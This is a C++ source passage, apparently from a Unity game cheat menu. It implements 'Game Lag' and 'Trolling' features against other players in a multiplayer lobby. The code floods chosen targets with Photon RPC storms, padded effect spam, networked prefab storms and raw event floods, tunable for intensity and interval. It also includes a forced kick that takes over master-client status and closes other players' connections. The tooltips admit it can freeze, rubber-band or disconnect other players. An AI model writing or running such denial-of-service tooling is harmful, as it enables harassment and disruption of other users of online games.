    if (method == LM_AUTO) {
        if (g_lag.backend == LB_PHOTON) {
            // Game load first: real targeted RPCs, then prefab storm, then the
            // legacy Photon network flood as a last-resort fallback.
            ok = LGameRpcBatch(actors, players, count, false, sent);
            method = LM_GAME_RPC;
            if (!ok || sent == 0) {
                int pSent = 0;
                bool pOk = LGamePrefabBatch(actors, players, count, pSent);
                if (pOk && pSent > 0) { sent = pSent; ok = true; method = LM_GAME_PREFAB; }
                else if (sent == 0) {
                    int eSent = 0;
                    bool eOk = LPhotonEventBatch(actors, count, eSent);
                    if (eOk && eSent > 0) { sent = eSent; ok = true; method = LM_PHOTON_EVENTS; }
                }
            }
        } else if (g_lag.backend == LB_MIRROR) {
            ok = LMirrorSendBatch(count, sent);
            method = LM_MIRROR;
        } else if (g_lag.backend == LB_NETCODE) {
            ok = LNgoRpcBatch(count, sent);
            method = LM_NGO;
        } else {
            ok = LGenericBatch(actors, players, count, sent);
            method = LM_GENERIC;
        }
    } else {
        switch (method) {
            case LM_GAME_RPC: ok = LGameRpcBatch(actors, players, count, false, sent); break;
            case LM_GAME_EFFECT: ok = LGameRpcBatch(actors, players, count, true, sent); break;
            case LM_GAME_PREFAB: ok = LGamePrefabBatch(actors, players, count, sent); break;
            case LM_PHOTON_EVENTS: ok = LPhotonEventBatch(actors, count, sent); break;
            case LM_PHOTON_RPC: ok = LPhotonRpcBatch(actors, players, count, sent); break;
            case LM_MIRROR: ok = LMirrorSendBatch(count, sent); break;
            case LM_NGO: ok = LNgoRpcBatch(count, sent); break;
            case LM_GENERIC:
            default: ok = LGenericBatch(actors, players, count, sent); break;
        }
    }
    g_lag.sentLast = sent;
    g_lag.sentTotal += sent;
    if (!ok) {
        g_lag.failStreak++;
        if (g_menu && g_menu->realNow >= g_lag.nextErrorLog) {
            g_lag.nextErrorLog = g_menu->realNow + 4.f;
            Log("lag: send failed (%s) backend=%s method=%s", g_lag.lastError.c_str(),
                g_lag.backendName.c_str(), kMethodNames[method]);
        }
    } else {
        g_lag.failStreak = 0;
    }
    return ok;
}

std::string LStatusLine() {
    LDetectBackend();
    LRefreshTargetList(false);
    std::string target;
    if (g_lag.targetMode == LT_ALL) target = "All players";
    else if (g_lag.targetMode == LT_NEAREST) target = "Nearest player";
    else if (g_lag.targetMode == LT_AIMED) target = "Aimed player";
    else {
        if (g_lag.selected >= 0 && g_lag.selected < (int) g_lag.targets.size())
            target = g_lag.targets[g_lag.selected].name;
        else target = "Selected (none)";
    }
    int method = g_lag.method;
    if (method < 0 || method >= kMethodCount) method = LM_AUTO;
    std::string prefStr = g_lag.prefabCount >= 0 ? std::to_string(g_lag.prefabCount) : "not scanned";
    char buf[640];
    snprintf(buf, sizeof(buf),
             "Game Lag %s | %s (%s) | target: %s | method: %s | game RPCs: %d (%d effect, "
             "%d confirmed) | prefabs: %s | sent: %lld | players: %d%s%s",
             g_lag.floodOn ? "ON" : "OFF", g_lag.backendName.c_str(), g_lag.backendDetail.c_str(),
             target.c_str(), kMethodNames[method], g_lag.rpcCount, g_lag.rpcEffect,
             g_lag.rpcConfirmed, prefStr.c_str(), g_lag.sentTotal, (int) g_lag.targets.size(),
             g_lag.lastError.empty() ? "" : " | ", g_lag.lastError.c_str());
    return std::string(buf);
}

void LUpdateToggleMod() {
    if (!g_menu) return;
    if (auto* m = g_menu->FindMod("lag_flood")) m->enabled = g_lag.floodOn;
}

void LSetFlood(bool on) {
    g_lag.floodOn = on;
    g_lag.nextFloodAt = 0.f;
    LUpdateToggleMod();
}

std::string LTargetLabel() {
    if (g_lag.targetMode == LT_ALL) return "All players";
    if (g_lag.targetMode == LT_NEAREST) return "Nearest player";
    if (g_lag.targetMode == LT_AIMED) return "Aimed player";
    if (g_lag.selected >= 0 && g_lag.selected < (int) g_lag.targets.size())
        return g_lag.targets[g_lag.selected].name;
    return "Selected player";
}

} // namespace

// ---------------------------------------------------------------------------
// v4.5: remote-only Trolling actions (target another player in the lobby)
// ---------------------------------------------------------------------------
void Menu::TrollTargetCycle(int dir) {
    LDetectBackend();
    LRefreshTargetList(true);
    int n = (int) g_lag.targets.size();
    if (n <= 0) {
        Notify("No other players found (join a private lobby first)", 2.4f);
        return;
    }
    if (g_lag.targetMode != LT_SELECTED || g_lag.selected < 0 || g_lag.selected >= n)
        g_lag.selected = dir >= 0 ? 0 : n - 1;
    else
        g_lag.selected = (g_lag.selected + (dir >= 0 ? 1 : n - 1)) % n;
    g_lag.targetMode = LT_SELECTED;
    if (auto* m = FindMod("lag_target_mode")) m->cycleIndex = LT_SELECTED;
    Notify("Troll target: " + g_lag.targets[g_lag.selected].name, 2.2f);
    Log("troll target: %s (%d/%d)", g_lag.targets[g_lag.selected].name.c_str(), g_lag.selected + 1, n);
}

void Menu::TrollTargetBurst(int kind) {
    LDetectBackend();
    LRefreshTargetList(true);
    if (g_lag.targets.empty()) {
        Notify("No other players found (private lobby only)", 2.4f);
        return;
    }
    int savedMethod = g_lag.method;
    int method = savedMethod;
    switch (kind) {
        case 0: method = LM_GAME_EFFECT; break;
        case 1: method = LM_GAME_RPC; break;
        case 2: method = LM_GAME_PREFAB; break;
        case 3: method = LM_PHOTON_EVENTS; break;
        default: method = LM_AUTO; break;
    }
    g_lag.method = method;
    if ((method == LM_GAME_PREFAB || method == LM_AUTO) && g_lag.prefabCount < 0)
        g_lag.prefabCount = NetSpawnLagCandidates();
    int count = method == LM_GAME_PREFAB ? 12 : 60;
    int sent = 0;
    bool ok = LSendBatch(count, sent);
    g_lag.method = savedMethod;
    const char* what = kind == 0 ? "effect spam" : kind == 1 ? "RPC storm" :
                       kind == 2 ? "prefab storm" : kind == 3 ? "event burst" : "lag burst";
    std::string target = LTargetLabel();
    std::string msg = std::string("Troll ") + what + " -> " + target;
    if (ok && sent > 0) msg += " (" + std::to_string(sent) + " sent)";
    else if (!g_lag.lastError.empty()) msg += " failed: " + g_lag.lastError;
    else msg += " failed";
    Notify(msg, 3.2f);
    Log("troll burst: kind=%d target=%s sent=%d ok=%d err=%s", kind, target.c_str(), sent,
        ok ? 1 : 0, g_lag.lastError.c_str());
}

void Menu::TrollTargetKick() {
    LDetectBackend();
    LRefreshTargetList(true);
    if (g_lag.targets.empty()) {
        Notify("No other players found", 2.2f);
        return;
    }
    if (g_lag.targetMode == LT_ALL) {
        Notify("Pick Nearest, Aimed or Selected target mode first", 3.f);
        return;
    }
    std::vector<int> actors;
    std::vector<void*> players;
    LResolveTargets(actors, players);
    std::vector<void*> live;
    for (void* pl : players) if (pl) live.push_back(pl);
    if (live.empty()) {
        Notify("Target player not resolved", 2.2f);
        return;
    }
    void* pn = LPhotonClass();
    if (!pn) {
        Notify("Kick needs Photon PUN", 2.2f);
        return;
    }
    MethodRef mLocal = FindMethod(pn, "get_LocalPlayer", {}, false);
    MethodRef mSet = FindMethod(pn, "SetMasterClient", {TS::Wildcard()}, false);
    MethodRef mClose = FindMethod(pn, "CloseConnection", {TS::Wildcard()}, false);
    if (!mClose.valid()) {
        Notify("Photon CloseConnection unavailable", 2.2f);
        return;
    }
    bool lok = false;
    void* lp = LInvokeGet(mLocal, nullptr, nullptr, &lok);
    if (lp && mSet.valid()) {
        void* pa[1] = {lp};
        LInvokeOk(mSet, nullptr, pa);
    }
    int n = 0;
    for (void* pl : live) {
        void* pa[1] = {pl};
        if (LInvokeOk(mClose, nullptr, pa)) n++;
    }
    std::string target = LTargetLabel();
    if (n > 0) Notify("Kick requested for " + target + " (private lobby)", 2.6f);
    else Notify("Kick rejected by Photon", 2.2f);
    Log("troll kick: target=%s players=%zu sent=%d", target.c_str(), live.size(), n);
}

// ---------------------------------------------------------------------------
// mods
// ---------------------------------------------------------------------------
void Menu::BuildLagMods() {
    g_lag.backendScanned = false;
    g_lag.floodOn = false;
    g_lag.targetMode = LT_ALL;
    g_lag.selected = 0;
    g_lag.method = LM_AUTO;
    g_lag.payloadIdx = 1;
    g_lag.intensity = 10.f;
    g_lag.interval = 0.08f;
    g_lag.sentTotal = 0;
    g_lag.sentLast = 0;
    g_lag.lastError.clear();
    g_lag.targets.clear();
    g_lag.seq = 0;
    g_lag.rpcCount = 0;
    g_lag.rpcConfirmed = 0;
    g_lag.rpcEffect = 0;
    g_lag.prefabCount = -1;
    g_lag.prefabStormUsed = false;
    g_rpcEntries.clear();
    g_rpcScanned = false;
    g_rpcNextScan = 0.f;
    g_rpcHeavyNext = 0.f;
    g_rpcLastLogged = -1;

    if (auto* m = AddMod(11, "lag_target_mode", "Lag Target", ModType::Cycle, nullptr, nullptr,
                         [this](int idx) {
                             g_lag.targetMode = idx < 0 ? 0 : (idx > 3 ? 3 : idx);
                             g_lag.nextTargetRefresh = 0.f;
                         },
                         {"All Players", "Nearest Player", "Aimed Player", "Selected Player"},
                         false, nullptr,
                         "Who the lag methods are aimed at. Game RPC Storm and Game Effect Spam send "
                         "real in-game Photon RPCs only to the selected actor(s), so the target's own "
                         "client runs the game's effect/sound/gameplay methods. Game Prefab Storm is "
                         "lobby-wide because PhotonNetwork.Instantiate broadcasts to the room; it spawns "
                         "around the selected player's position when one is resolved. If a target cannot "
                         "be resolved the menu falls back to all players.")) {
        m->dynValue = []() {
            if (g_lag.targetMode == LT_SELECTED && g_lag.selected >= 0 &&
                g_lag.selected < (int) g_lag.targets.size())
                return g_lag.targets[g_lag.selected].name;
            return std::string();
        };
    }
    AddMod(11, "lag_next_target", "Target: Next Player", ModType::Action, nullptr, [this]() {
        LRefreshTargetList(true);
        if (g_lag.targets.empty()) { Notify("No players found", 2.f); return; }
        g_lag.selected = (g_lag.selected + 1) % (int) g_lag.targets.size();
        g_lag.targetMode = LT_SELECTED;
        if (auto* m = FindMod("lag_target_mode")) m->cycleIndex = LT_SELECTED;
        Notify("Lag target: " + g_lag.targets[g_lag.selected].name, 2.f);
    }, nullptr, {}, false, nullptr,
        "Cycles the selected player forward and switches the target mode to Selected Player.");
    AddMod(11, "lag_prev_target", "Target: Previous Player", ModType::Action, nullptr, [this]() {
        LRefreshTargetList(true);
        if (g_lag.targets.empty()) { Notify("No players found", 2.f); return; }
        g_lag.selected = (g_lag.selected + (int) g_lag.targets.size() - 1) % (int) g_lag.targets.size();
        g_lag.targetMode = LT_SELECTED;
        if (auto* m = FindMod("lag_target_mode")) m->cycleIndex = LT_SELECTED;
        Notify("Lag target: " + g_lag.targets[g_lag.selected].name, 2.f);
    }, nullptr, {}, false, nullptr,
        "Cycles the selected player backward and switches the target mode to Selected Player.");
    AddMod(11, "lag_status", "Lag Status / Players", ModType::Action, nullptr, [this]() {
        LRefreshTargetList(true);
        LRefreshRpcEntries(false);
        std::string s = LStatusLine();
        if (!g_lag.targets.empty()) {
            s += " | ";
            for (size_t i = 0; i < g_lag.targets.size() && i < 5; i++) {
                if (i) s += ", ";
                s += g_lag.targets[i].name;
            }
            if (g_lag.targets.size() > 5) s += ", ...";
        }
        Notify(s, 7.f);
        Log("lag status: %s", s.c_str());
    }, nullptr, {}, false, nullptr,
        "Shows the detected backend, current target and method, discovered game RPC counts "
        "(total / effect-capable / [PunRPC]-confirmed), prefab-storm candidates, total game-load "
        "events sent, and the names of up to five other players in the lobby.");
    AddMod(11, "lag_method", "Lag Method", ModType::Cycle, nullptr, nullptr, [this](int idx) {
        g_lag.method = (idx < 0 || idx >= kMethodCount) ? 0 : idx;
        if (g_lag.method == LM_GAME_PREFAB || g_lag.method == LM_AUTO) {
            g_lag.prefabCount = NetSpawnLagCandidates();
        }
    }, {"Auto (game load first)", "Game RPC Storm (targeted)", "Game Effect Spam (targeted)",
        "Game Prefab Storm (lobby)", "Photon Targeted Events", "Photon Raw RPC Flood",
        "Mirror Message Flood", "Netcode RPC Flood", "Generic Sync Storm"}, false, nullptr,
        "Auto uses real game-load traffic on Photon (Game RPC Storm, then Game Prefab Storm, then "
        "legacy Photon events). Game RPC Storm discovers real [PunRPC] methods on every PhotonView "
        "and calls them on the target player's client, making their game execute effect/sound/gameplay "
        "code repeatedly. Game Effect Spam restricts that to effect/sound/particle/animation methods "
        "with padded arguments. Game Prefab Storm spawns auto-detected networked prefabs at the "
        "target position and recycles them so the target's game must instantiate/render/physics them "
        "non-stop (lobby-wide). The remaining methods are network-only floods kept as fallbacks. "
        "Private/offline lobbies only.");
    AddMod(11, "lag_payload", "Lag Payload Size", ModType::Cycle, nullptr, nullptr, [this](int idx) {
        g_lag.payloadIdx = idx < 0 ? 0 : (idx > 4 ? 4 : idx);
    }, {"96 B", "192 B (default)", "320 B", "480 B", "768 B"}, false, nullptr,
        "Padding size for Photon event Hashtables, raw RPC strings, and Game Effect Spam string "
        "arguments. Larger payloads force more serialization/deserialization and allocation on the "
        "target's client, but Photon rejects events above its configured event-size limit; lower "
        "the size if no events are sent.");
    AddSlider(11, "lag_intensity", "Lag Intensity", 1.f, 40.f, 1.f, 10.f,
              [this](float v) { g_lag.intensity = v; }, "x", 0,
              "Calls/events per flood burst (10 = light stream, 40 = heavy). Game Prefab Storm spawns "
              "1-12 objects per burst and caps active storm objects at 20 + intensity x 1.5.");
    AddSlider(11, "lag_interval", "Lag Interval", 0.02f, 0.75f, 0.01f, 0.08f,
              [this](float v) { g_lag.interval = v; }, "s", 2,
              "Seconds between flood bursts while Lag Flood is ON. 0.02 s is the most aggressive "
              "setting; 0.75 s is a slow trickle.");
    AddMod(11, "lag_flood", "Lag Flood", ModType::Toggle, [this](bool on) {
        LSetFlood(on);
        if (on) {
            LRefreshTargetList(true);
            LRefreshRpcEntries(false);
            g_lag.prefabCount = NetSpawnLagCandidates();
            Notify("Game Lag ON - " + LStatusLine(), 5.f);
        } else {
            Notify("Game Lag OFF (use Cleanup Game Prefab Storm to remove spawned prefabs)", 2.4f);
        }
    }, nullptr, nullptr, {}, true, nullptr,
        "Continuously runs the selected game-load or network method at the chosen interval. Game "
        "RPC Storm / Effect Spam make the target's own game execute real networked methods; Game "
        "Prefab Storm floods the room with real networked objects at the target position. DANGER: "
        "private/offline lobbies only; this can freeze, rubber-band or disconnect other players "
        "(and Prefab Storm also loads your own client).");
    AddMod(11, "lag_burst", "Lag Burst (one shot)", ModType::Action, nullptr, [this]() {
        LDetectBackend();
        LRefreshTargetList(true);
        LRefreshRpcEntries(false);
        int n = (int) (g_lag.intensity * 25.f);
        if (n < 25) n = 25;
        if (n > 600) n = 600;
        int sent = 0;
        bool ok = LSendBatch(n, sent);
        char b[300];
        snprintf(b, sizeof(b), "Game lag burst: %d item(s) via %s%s%s", sent,
                 g_lag.backendName.c_str(), g_lag.lastError.empty() ? "" : " | ",
                 g_lag.lastError.c_str());
        Notify(b, 3.2f);
        Log("lag burst: ok=%d sent=%d total=%lld", ok ? 1 : 0, sent, g_lag.sentTotal);
    }, nullptr, {}, true, nullptr,
        "Sends one immediate burst with the selected target/method. Game RPC/Effect bursts send "
        "intensity x 25 RPC calls (capped at 300); Prefab Storm spawns up to 12 networked objects; "
        "network methods send intensity x 25 events (capped at 600).");
    AddMod(11, "lag_game_scan", "Scan Game RPCs (Game Lag)", ModType::Action, nullptr, [this]() {
        LDetectBackend();
        LRefreshRpcEntries(true);
        int prefabs = NetSpawnLagCandidates();
        g_lag.prefabCount = prefabs;
        std::string sample;
        for (size_t i = 0; i < g_rpcEntries.size() && i < 4; i++) {
            if (i) sample += ", ";
            sample += g_rpcEntries[i].name;
        }
        char b[420];
        snprintf(b, sizeof(b),
                 "Game lag scan: %d RPC(s) (%d confirmed, %d effect), prefabs: %d, sample: %s%s",
                 g_lag.rpcCount, g_lag.rpcConfirmed, g_lag.rpcEffect, prefabs,
                 sample.empty() ? "-" : sample.c_str(),
                 g_lag.rpcCount > 4 ? ", ..." : "");
        Notify(b, 7.f);
        Log("lag game scan: %s", b);
    }, nullptr, {}, false, nullptr,
        "Rescans all PhotonViews and their components for real [PunRPC] methods (with a fallback "
        "name scan when attribute metadata is unavailable) and refreshes the safe networked-prefab "
        "list used by Game Prefab Storm. Reports confirmed/effect counts and example method names.");
    AddMod(11, "lag_prefab_cleanup", "Cleanup Game Prefab Storm", ModType::Action, nullptr, [this]() {
        int n = NetSpawnLagCleanup();
        char b[96];
        snprintf(b, sizeof(b), "Game prefab storm: %d object(s) removed", n);
        Notify(b, 2.6f);
        Log("lag prefab cleanup: %d", n);
    }, nullptr, {}, false, nullptr,
        "Destroys every networked prefab spawned by Game Prefab Storm (PhotonNetwork.Destroy) "
        "without touching objects spawned by the normal Net Spawner tab.");
    AddMod(11, "lag_stop", "Stop Lag / Reset Counters", ModType::Action, nullptr, [this]() {
        LSetFlood(false);
        int cleaned = NetSpawnLagCleanup();
        g_lag.sentLast = 0;
        g_lag.lastError.clear();
        char b[128];
        if (cleaned > 0) snprintf(b, sizeof(b), "Game lag stopped, %d storm prefab(s) removed", cleaned);
        else snprintf(b, sizeof(b), "Game lag stopped, counters cleared");
        Notify(b, 2.4f);
    }, nullptr, {}, false, nullptr,
        "Turns Lag Flood off, stops future bursts, destroys any prefabs spawned by Game Prefab "
        "Storm, and clears the error/status counters. Does not change the selected target, method "
        "or payload.");

    // The flood toggle is driven by both the mod and the Stop action.
    if (auto* m = FindMod("lag_flood")) m->enabled = false;
    if (auto* m = FindMod("lag_payload")) m->cycleIndex = g_lag.payloadIdx;
    if (auto* m = FindMod("lag_method")) m->cycleIndex = g_lag.method;
}

void Menu::LagTick(float rd) {
    (void) rd;
    if (!g_lag.floodOn) return;
    float now = realNow;
    if (now < g_lag.nextFloodAt) return;
    g_lag.nextFloodAt = now + (g_lag.interval > 0.01f ? g_lag.interval : 0.01f);
    int count = (int) g_lag.intensity;
    if (count < 1) count = 1;
    if (count > 200) count = 200;
    int sent = 0;
    LSendBatch(count, sent);
}

void Menu::LagReset() {
    g_lag.floodOn = false;
    g_lag.nextFloodAt = 0.f;
    g_lag.targetMode = LT_ALL;
    g_lag.selected = 0;
    g_lag.method = LM_AUTO;
    g_lag.payloadIdx = 1;
    g_lag.intensity = 10.f;
    g_lag.interval = 0.08f;
    g_lag.sentLast = 0;
    g_lag.lastError.clear();
    g_lag.lastResolveNote.clear();
    g_lag.rpcCount = 0;
    g_lag.rpcConfirmed = 0;
    g_lag.rpcEffect = 0;
    g_lag.prefabCount = -1;
    g_lag.prefabStormUsed = false;
    NetSpawnLagCleanup();
    g_rpcEntries.clear();
    g_rpcScanned = false;
    g_rpcNextScan = 0.f;
    g_rpcHeavyNext = 0.f;
    g_rpcLastLogged = -1;
    if (auto* m = FindMod("lag_flood")) m->enabled = false;
    if (auto* m = FindMod("lag_target_mode")) m->cycleIndex = LT_ALL;
    if (auto* m = FindMod("lag_method")) m->cycleIndex = LM_AUTO;
    if (auto* m = FindMod("lag_payload")) m->cycleIndex = g_lag.payloadIdx;
}

} // namespace UM
